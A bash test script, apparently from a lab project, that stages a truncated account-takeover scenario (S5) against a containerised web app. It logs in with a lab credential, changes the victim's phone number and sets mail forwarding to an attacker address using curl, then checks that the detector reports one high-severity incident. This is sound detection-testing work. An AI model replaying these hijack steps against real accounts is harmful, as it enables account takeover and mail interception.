#!/bin/bash
# S5 - attack truncated: only B2 + B3, no token replay, no password change.
set -u
source "$(dirname "$0")/common.sh"

out=$(begin_result S5)
reset_lab

docker exec -i "$ATTACKER" bash -s <<'EOS'
set -e
BASE=http://172.26.0.2:8000

# B2 account hijack
curl -s -o /dev/null -c /tmp/s5_c.jar -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' \
    --data-urlencode 'password=Us3r01_DATN!2026'
curl -s -o /dev/null -b /tmp/s5_c.jar -c /tmp/s5_c.jar \
    -X POST "$BASE/profile" --data-urlencode 'phone=+84-900-000-000'

# B3 mailbox hijack only
curl -s -o /dev/null -b /tmp/s5_c.jar -c /tmp/s5_c.jar \
    -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
curl -s -o /dev/null -b /tmp/s5_c.jar -c /tmp/s5_c.jar \
    -X POST "$BASE/mail/send" \
    --data-urlencode 'to=user01@datn.local' \
    --data-urlencode 'subject=Forward test' \
    --data-urlencode 'body=forwarded body'
EOS

run_detect "$out"
save_meta "$out" S5 attack "1 incident High" '{"incidents":1,"severity":"high"}'
